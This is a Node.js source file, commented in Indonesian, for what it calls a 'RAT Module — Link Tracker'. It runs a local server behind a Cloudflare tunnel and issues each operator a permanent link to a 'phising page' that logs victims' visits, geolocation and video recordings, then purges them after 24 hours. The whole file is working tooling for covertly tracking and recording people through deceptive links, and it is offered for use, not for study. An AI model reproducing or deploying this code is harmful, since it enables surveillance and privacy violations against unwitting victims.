/**
 * RAT Module — Link Tracker (Single Server)
 * 
 * Arsitektur:
 *  - 1 express server pusat (port 3100) di-spawn SEKALI saat init
 *  - 1 cloudflared tunnel → URL tersimpan di state
 *  - sessionId auto-generate per username, PERMANEN
 *  - Capture TTL 24 jam (cron hapus)
 * 
 * Endpoint internal (dipanggil index.js):
 *  - status(username)   → auto-create sessionId, return link + captures
 *  - clear(username)    → hapus captures user (link tetap aktif)
 * 
 * Public path (via tunnel):
 *  - GET  /s/:sessionId           → phising page
 *  - POST /s/:sessionId/visit     → log visit
 *  - POST /s/:sessionId/capture   → capture lokasi
 */

const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { spawn, execSync } = require('child_process');

// ============================================================
// CONFIG
// ============================================================
const serverConfigs = require('../config.cjs');

let SERVER_ID = 'v1';
let RAT_DIR, SESSION_FILE, CAPTURE_DIR, SERVER_SCRIPT, PHISING_PAGE, RAT_PORT;
let TUNNEL_MODE = 'quick';     // local | quick | named
let TUNNEL_HOSTNAME = null;    // untuk mode named
let TUNNEL_TOKEN = null;       // untuk mode named

function setupPaths(id) {
    SERVER_ID = id;
    const config = serverConfigs[SERVER_ID];

    if (!config) {
        log.error(`[RAT] Server ID '${SERVER_ID}' tidak ditemukan di config.js`);
        process.exit(1);
    }

    RAT_DIR         = config.ratDir;
    SESSION_FILE    = config.ratSession;
    CAPTURE_DIR     = config.ratCaptureDir;
    SERVER_SCRIPT   = path.join(__dirname, 'server.cjs');
    PHISING_PAGE    = path.join(__dirname, 'page', 'index.html');
    RAT_PORT        = config.ratPort;

    // Mode tunnel dari config.js (.tunnel.json)
    const t = config.tunnel || {};
    TUNNEL_MODE     = t.mode || 'quick';
    TUNNEL_HOSTNAME = t.hostname || null;
    TUNNEL_TOKEN    = config.tunnelToken || null;
}

const CAPTURE_TTL_MS      = 24 * 60 * 60 * 1000;   // 24 jam
const CLEANUP_INTERVAL_MS = 60 * 60 * 1000;        // 1 jam
const TUNNEL_TIMEOUT_MS   = 20000;

// ============================================================
// STATE
// ============================================================
let state = {
    users: {},          // { username: { sessionId, createdAt } }
    tunnel: {
        url: null,
        updatedAt: 0
    }
};

let serverProc = null;
let tunnelProc = null;

// ============================================================
// HELPERS
// ============================================================
const log = {
    info: (msg, data = '') => console.log(`[📢] ${msg}`, data ? JSON.stringify(data) : ''),
    success: (msg, data = '') => console.log(`[✅] ${msg}`, data ? JSON.stringify(data) : ''),
    error: (msg, data = '') => console.error(`[❌] ${msg}`, data ? JSON.stringify(data) : ''),
    warn: (msg, data = '') => console.warn(`[❗] ${msg}`, data ? JSON.stringify(data) : ''),
    api: (msg, data = '') => console.log(`[🔥] ${msg}`, data ? JSON.stringify(data) : '')
};

function ensureDir(dir) {
    if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
}

function loadState() {
    ensureDir(RAT_DIR);
    ensureDir(CAPTURE_DIR);
    try {
        if (fs.existsSync(SESSION_FILE)) {
            const raw = fs.readFileSync(SESSION_FILE, 'utf8');
            const parsed = JSON.parse(raw);
            state.users = parsed?.users && typeof parsed.users === 'object' ? parsed.users : {};
            state.tunnel = parsed?.tunnel || { url: null, updatedAt: 0 };
        }
    } catch (e) {
        log.error('Failed to load state:', e.message);
        state = { users: {}, tunnel: { url: null, updatedAt: 0 } };
    }
}

function restoreSessionsFromFolders() {
    if (!fs.existsSync(CAPTURE_DIR)) return;
    
    const folders = fs.readdirSync(CAPTURE_DIR);
    let restoredCount = 0;

    for (const folder of folders) {
        if (!folder.includes('|')) continue;
        
        const parts = folder.split('|');
        if (parts.length !== 2) continue;

        const [username, sessionId] = parts;

        // Jika user belum ada di state (misal sessions.json hilang)
        if (!state.users[username]) {
            const isUuid = /^[a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12}$/i.test(sessionId) || /^[a-f0-9]{32}$/i.test(sessionId);
            if (!isUuid) continue;

            // Coba ambil tanggal created dari file pertama di folder
            let createdAt = now();
            try {
                const files = fs.readdirSync(path.join(CAPTURE_DIR, folder));
                if (files.length > 0) {
                    const firstFile = path.join(CAPTURE_DIR, folder, files[0]);
                    const stats = fs.statSync(firstFile);
                    createdAt = stats.birthtimeMs || stats.ctimeMs || now();
                }
            } catch (e) {}

            // Restore!
            state.users[username] = { sessionId, createdAt };
            restoredCount++;
            log.success(`Restored session: ${username} -> ${sessionId.slice(0, 8)}`);
        }
    }

    if (restoredCount > 0) {
        saveState();
        log.info(`[RESTORE] Restored ${restoredCount} session(s) from capture folders.`);
    }
}

function saveState() {
    try {
        ensureDir(RAT_DIR);
        fs.writeFileSync(SESSION_FILE, JSON.stringify(state, null, 2));
    } catch (e) {
        log.error('Failed to save state:', e.message);
    }
}

function now() { return Date.now(); }

// ============================================================
// KILL PORT
// ============================================================
function killPort(port) {
    try {
        const isTermux = (process.env.PREFIX || "").includes("com.termux");
        if (isTermux) {
            // Termux pakai pkill
            execSync(`pkill -f "server.cjs --port=${port}"`, { stdio: 'ignore' });
        } else {
            // Linux VPS pakai fuser/lsof
            execSync(`fuser -k ${port}/tcp 2>/dev/null || true`, { stdio: 'ignore' });
            execSync(`lsof -ti:${port} | xargs kill -9 2>/dev/null || true`, { stdio: 'ignore' });
        }
        log.info(`Port ${port} cleaned up`);
    } catch (e) {}
}

// ============================================================
// SPAWN SERVER
// ============================================================
async function spawnRatServer() {
    return new Promise((resolve, reject) => {
        let proc;
        try {
            proc = spawn(process.execPath, [SERVER_SCRIPT, `--port=${RAT_PORT}`, `--server-id=${SERVER_ID}`], {
                cwd: path.dirname(SERVER_SCRIPT),
                stdio: ['ignore', 'pipe', 'pipe'],
                detached: false
            });
        } catch (e) {
            return reject(new Error('Failed spawn rat server: ' + e.message));
        }

        let resolved = false;
        const timeout = setTimeout(() => {
            if (!resolved) {
                resolved = true;
                try { proc.kill('SIGTERM'); } catch {}
                reject(new Error('RAT server timeout (15s)'));
            }
        }, 15000);

        proc.stdout.on('data', (data) => {
            process.stdout.write(data);
            if (/listening|ready|started/i.test(data.toString()) && !resolved) {
                resolved = true;
                clearTimeout(timeout);
                resolve(proc);
            }
        });

        proc.stderr.on('data', (data) => {
            process.stderr.write(data);
            if (/listening|ready|started/i.test(data.toString()) && !resolved) {
                resolved = true;
                clearTimeout(timeout);
                resolve(proc);
            }
        });

        proc.on('error', (err) => {
            if (!resolved) {
                resolved = true;
                clearTimeout(timeout);
                reject(err);
            }
        });

        proc.on('exit', (code) => {
            if (!resolved) {
                resolved = true;
                clearTimeout(timeout);
                reject(new Error('RAT server exited with code ' + code));
            }
            log.warn(`RAT server exited (code ${code})`);
            serverProc = null;
        });

        // Ping HTTP cadangan (kalau log gagal ditangkap)
        const checkInterval = setInterval(async () => {
            if (resolved) {
                clearInterval(checkInterval);
                return;
            }
            try {
                const res = await fetch(`http://127.0.0.1:${RAT_PORT}/health`);
                if (res.ok && !resolved) {
                    resolved = true;
                    clearTimeout(timeout);
                    clearInterval(checkInterval);
                    resolve(proc);
                }
            } catch (e) {
                // Abaikan, server belum siap
            }
        }, 1000);
    });
}

// ============================================================
// SPAWN TUNNEL (ikut TUNNEL_MODE)
//   local -> tidak spawn apa pun (cuma 127.0.0.1)
//   quick -> cloudflared tunnel --url (URL acak trycloudflare.com)
//   named -> cloudflared tunnel run --token (domain asli)
// ============================================================
async function spawnTunnel() {
    if (TUNNEL_MODE === 'local') {
        return { proc: null, url: null, local: true };
    }

    if (TUNNEL_MODE === 'named') {
        return spawnNamedTunnel();
    }

    return spawnQuickTunnel();
}

// quick: URL acak trycloudflare.com (tanpa domain/token)
async function spawnQuickTunnel() {
    return new Promise((resolve, reject) => {
        let proc;
        try {
            proc = spawn('cloudflared', [
                'tunnel',
                '--url', `http://127.0.0.1:${RAT_PORT}`,
                '--metrics', '127.0.0.1:0',
                '--no-autoupdate'
            ], { stdio: ['ignore', 'pipe', 'pipe'] });
        } catch (e) {
            return reject(new Error('Failed spawn cloudflared: ' + e.message));
        }

        let resolved = false;
        const timeout = setTimeout(() => {
            if (!resolved) {
                resolved = true;
                try { proc.kill('SIGTERM'); } catch {}
                reject(new Error('Cloudflared timeout (no URL in 20s)'));
            }
        }, TUNNEL_TIMEOUT_MS);

        const onData = (data) => {
            const text = data.toString();
            const match = text.match(/https:\/\/[a-z0-9-]+\.trycloudflare\.com/i);
            if (match && !resolved) {
                resolved = true;
                clearTimeout(timeout);
                resolve({ proc, url: match[0] });
            }
        };

        proc.stderr.on('data', onData);
        proc.stdout.on('data', onData);

        proc.on('error', (err) => {
            if (!resolved) {
                resolved = true;
                clearTimeout(timeout);
                reject(err);
            }
        });

        proc.on('exit', (code) => {
            if (!resolved) {
                resolved = true;
                clearTimeout(timeout);
                reject(new Error('Cloudflared exit code ' + code));
            }
            log.warn(`Cloudflared exited (code ${code})`);
            tunnelProc = null;
        });
    });
}

// named: tunnel dengan token -> pakai domain asli (TUNNEL_HOSTNAME)
async function spawnNamedTunnel() {
    if (!TUNNEL_TOKEN) {
        throw new Error('mode named butuh token tunnel (TUNNEL_TOKEN / .tunnel.json)');
    }

    return new Promise((resolve, reject) => {
        let proc;
        const args = ['tunnel'];
        if (serverConfigs[SERVER_ID]?.tunnel?.http2) args.push('--protocol', 'http2');
        args.push('run', '--token', TUNNEL_TOKEN);

        try {
            proc = spawn('cloudflared', args, { stdio: ['ignore', 'pipe', 'pipe'] });
        } catch (e) {
            return reject(new Error('Failed spawn cloudflared: ' + e.message));
        }

        let resolved = false;
        const timeout = setTimeout(() => {
            if (!resolved) {
                resolved = true;
                try { proc.kill('SIGTERM'); } catch {}
                reject(new Error('Cloudflared named-tunnel timeout (20s)'));
            }
        }, TUNNEL_TIMEOUT_MS);

        const onData = (data) => {
            const text = data.toString();
            // Named tunnel tidak print URL publik, tapi print "Registered tunnel connection"
            if (/Registered tunnel connection|Connection .* registered/i.test(text) && !resolved) {
                resolved = true;
                clearTimeout(timeout);
                const url = TUNNEL_HOSTNAME
                    ? `https://${TUNNEL_HOSTNAME}`
                    : null;
                resolve({ proc, url });
            }
        };

        proc.stderr.on('data', onData);
        proc.stdout.on('data', onData);

        proc.on('error', (err) => {
            if (!resolved) {
                resolved = true;
                clearTimeout(timeout);
                reject(err);
            }
        });

        proc.on('exit', (code) => {
            if (!resolved) {
                resolved = true;
                clearTimeout(timeout);
                reject(new Error('Cloudflared exit code ' + code));
            }
            log.warn(`Cloudflared (named) exited (code ${code})`);
            tunnelProc = null;
        });
    });
}

// ============================================================
// SESSION LOGIC
// ============================================================
function getUserSession(username) {
    if (!state.users[username]) {
        const sessionId = crypto.randomUUID();
        state.users[username] = {
            sessionId,
            createdAt: now()
        };

        const folderName = `${username}|${sessionId}`;
        const sessionFolder = path.join(CAPTURE_DIR, folderName);
        if (!fs.existsSync(sessionFolder)) {
            fs.mkdirSync(sessionFolder, { recursive: true });
        }

        saveState();
        log.success(`Created new session for ${username}: ${sessionId.slice(0, 8)} (Folder: ${folderName})`);
    }
    return state.users[username];
}

function readCaptures(sessionId) {
    try {
        let dir = path.join(CAPTURE_DIR, sessionId);
        if (!fs.existsSync(dir)) {
            const dirs = fs.readdirSync(CAPTURE_DIR);
            const found = dirs.find(d => d.endsWith(`|${sessionId}`));
            if (found) dir = path.join(CAPTURE_DIR, found);
        }

        if (!fs.existsSync(dir)) return [];

        const files = fs.readdirSync(dir).filter(f => f.endsWith('.json'));
        const captures = [];
        const ttlCutoff = now() - CAPTURE_TTL_MS;

        for (const f of files) {
            try {
                const raw = fs.readFileSync(path.join(dir, f), 'utf8');
                const data = JSON.parse(raw);
                if (data && (data.type === 'location' || data.type === 'visit')) {
                    if (data.capturedAt && data.capturedAt < ttlCutoff) continue;
                    captures.push(data);
                }
            } catch {}
        }

        captures.sort((a, b) => (a.capturedAt || 0) - (b.capturedAt || 0));
        return captures;
    } catch { return []; }
}

function buildPublicUrl(sessionId) {
    // Mode local: akses hanya lewat device ini (127.0.0.1)
    if (TUNNEL_MODE === 'local') {
        return `http://127.0.0.1:${RAT_PORT}`;
    }

    if (!state.tunnel.url) return null;

    // Quick: https://xxx.trycloudflare.com
    // Named: https://<hostname>
    // (sama-sama base URL; consumer yang menempelkan /s/<sessionId>)
    return state.tunnel.url.replace(/\/$/, '');
}

// ============================================================
// PUBLIC API (dipanggil dari index.js)
// ============================================================

// STATUS (auto-create sessionId)
function status(username) {
    if (!username) {
        return { success: false, error: 'Missing username' };
    }

    const user = getUserSession(username);
    const captures = readCaptures(user.sessionId);
    const publicUrl = buildPublicUrl(user.sessionId);

    if (!publicUrl) {
        return {
            success: false,
            error: 'Tunnel belum siap, coba lagi sebentar.',
            sessionId: user.sessionId,
            publicUrl: null,
            captures
        };
    }

    return {
        success: true,
        sessionId: user.sessionId,
        publicUrl,
        mode: TUNNEL_MODE,
        createdAt: user.createdAt,
        captures
    };
}

// CLEAR (hapus captures, session tetap)
function clear(username, captureIds = []) {
    if (!username) return { success: false, error: 'Missing username' };
    if (!Array.isArray(captureIds)) return { success: false, error: 'captureIds harus array' };

    const user = state.users[username];
    if (!user) return { success: false, error: 'User tidak ditemukan' };

    // Filter: hanya string UUID non-empty
    const validIds = captureIds.filter(id => typeof id === 'string' && id.length > 0);
    if (validIds.length === 0) {
        return { success: true, message: 'Cleared 0 captures (no valid ids)' };
    }

    let deleted = 0;
    let targetDir = null;

    // Cari folder user (username|sessionId)
    if (fs.existsSync(CAPTURE_DIR)) {
        const found = fs.readdirSync(CAPTURE_DIR).find(d => d.endsWith(`|${user.sessionId}`));
        if (found) targetDir = path.join(CAPTURE_DIR, found);
    }

    // Jika folder tidak ditemukan, anggap sukses (mungkin sudah dihapus)
    if (!targetDir || !fs.existsSync(targetDir)) {
        return { success: true, message: 'Cleared 0 captures (folder not found)' };
    }

    try {
        const files = fs.readdirSync(targetDir);
        const timestampsToDelete = new Set();

        // 1. Hapus JSON yang id-nya match
        for (const f of files) {
            if (!f.endsWith('.json')) continue;
            try {
                const data = JSON.parse(fs.readFileSync(path.join(targetDir, f), 'utf8'));
                if (data.id && validIds.includes(data.id)) {
                    const match = f.match(/_(\d+)_/);
                    if (match) timestampsToDelete.add(match[1]);
                    fs.unlinkSync(path.join(targetDir, f));
                    deleted++;
                }
            } catch (e) {}
        }

        // 2. Hapus video pasangannya
        for (const f of files) {
            if (!f.endsWith('.webm') && !f.endsWith('.mp4')) continue;
            const match = f.match(/_(\d+)\./);
            const fileTs = match ? match[1] : null;
            if (fileTs && timestampsToDelete.has(fileTs)) {
                try {
                    fs.unlinkSync(path.join(targetDir, f));
                    deleted++;
                } catch (e) {}
            }
        }
    } catch (e) {
        return { success: false, error: 'Gagal hapus data: ' + e.message };
    }

    log.info(`Cleared ${deleted} captures for ${username} (ids: ${validIds.length})`);
    return { success: true, message: `Cleared ${deleted} captures` };
}

// Validasi sessionId (dipakai server.js via file system check)
function isValidSessionId(sessionId) {
    if (!sessionId) return false;
    for (const user of Object.values(state.users)) {
        if (user.sessionId === sessionId) return true;
    }
    return false;
}

// ============================================================
// CLEANUP CRON (Hapus capture > 24 jam per-file)
// ============================================================
function cleanup() {
    try {
        if (!fs.existsSync(CAPTURE_DIR)) return;
        const ttlCutoff = now() - CAPTURE_TTL_MS;
        let deletedJson = 0, deletedVideo = 0;

        const dirs = fs.readdirSync(CAPTURE_DIR);
        for (const d of dirs) {
            const dirPath = path.join(CAPTURE_DIR, d);
            if (!fs.statSync(dirPath).isDirectory()) continue;

            try {
                const files = fs.readdirSync(dirPath);
                for (const f of files) {
                    const filePath = path.join(dirPath, f);
                    if (f.endsWith('.json')) {
                        try {
                            const raw = fs.readFileSync(filePath, 'utf8');
                            const data = JSON.parse(raw);
                            if (data.capturedAt && data.capturedAt < ttlCutoff) {
                                fs.unlinkSync(filePath);
                                deletedJson++;
                            }
                        } catch {}
                    } else if (f.endsWith('.webm') || f.endsWith('.mp4')) {
                        try {
                            const stats = fs.statSync(filePath);
                            if (stats.mtimeMs < ttlCutoff) {
                                fs.unlinkSync(filePath);
                                deletedVideo++;
                            }
                        } catch {}
                    }
                }
            } catch {}
        }
        if (deletedJson > 0 || deletedVideo > 0) {
            log.info(`Cleanup: deleted ${deletedJson} JSON, ${deletedVideo} Video`);
        }
    } catch (e) {
        log.error('cleanup failed:', e.message);
    }
}

// ============================================================
// INIT
// ============================================================
async function init(v) {
    setupPaths(v);
    loadState();
    restoreSessionsFromFolders();

    // Bersihkan port dari proses zombie
    killPort(RAT_PORT);
    await new Promise(r => setTimeout(r, 1000));

    // Spawn server
    try {
        serverProc = await spawnRatServer();
    } catch (e) {
        log.error('Failed to spawn RAT server:', e.message);
        // Tetap lanjut supaya main server tidak crash
    }

    // Spawn tunnel (kecuali mode local)
    if (TUNNEL_MODE === 'local') {
        state.tunnel.url = `http://127.0.0.1:${RAT_PORT}`;
        state.tunnel.updatedAt = now();
        saveState();
        log.info(`[RAT] Mode LOCAL — akses lewat http://127.0.0.1:${RAT_PORT} (tidak di-expose ke internet)`);
    } else {
        try {
            const t = await spawnTunnel();
            tunnelProc = t.proc;
            state.tunnel.url = t.url;
            state.tunnel.updatedAt = now();
            saveState();
            log.success(`Tunnel (${TUNNEL_MODE}) URL: ${t.url}`);
        } catch (e) {
            log.error('Failed to spawn tunnel:', e.message);
            // Tetap lanjut — tunnel akan di-retry nanti
        }
    }

    // Auto-restart tunnel kalau mati (tidak perlu untuk mode local)
    if (TUNNEL_MODE !== 'local') {
        setInterval(async () => {
            if (!tunnelProc) {
                log.warn('Tunnel mati, mencoba restart...');
                try {
                    const t = await spawnTunnel();
                    tunnelProc = t.proc;
                    state.tunnel.url = t.url;
                    state.tunnel.updatedAt = now();
                    saveState();
                    log.success(`Tunnel restarted: ${t.url}`);
                } catch (e) {
                    log.error('Tunnel restart failed:', e.message);
                }
            }
        }, 60000);
    }

    // Auto-restart server kalau mati
    setInterval(async () => {
        if (!serverProc) {
            log.warn('RAT server mati, mencoba restart...');
            try {
                serverProc = await spawnRatServer();
                log.success('RAT server restarted');
            } catch (e) {
                log.error('Server restart failed:', e.message);
            }
        }
    }, 30000);

    // Cleanup cron
    setInterval(() => {
        try { cleanup(); }
        catch (e) { log.error('cleanup cron error:', e.message); }
    }, CLEANUP_INTERVAL_MS);

    // log.info(`Cleanup cron started (every ${CLEANUP_INTERVAL_MS / 1000 / 60} minutes)`);
}

// Graceful shutdown
function shutdown() {
    log.info('Shutting down RAT...');
    if (serverProc) { try { serverProc.kill('SIGTERM'); } catch {} }
    if (tunnelProc) { try { tunnelProc.kill('SIGTERM'); } catch {} }
}

process.on('SIGTERM', shutdown);
process.on('SIGINT', shutdown);

// ============================================================
// EXPORT
// ============================================================
module.exports = {
    init,
    status,
    clear,
    isValidSessionId
};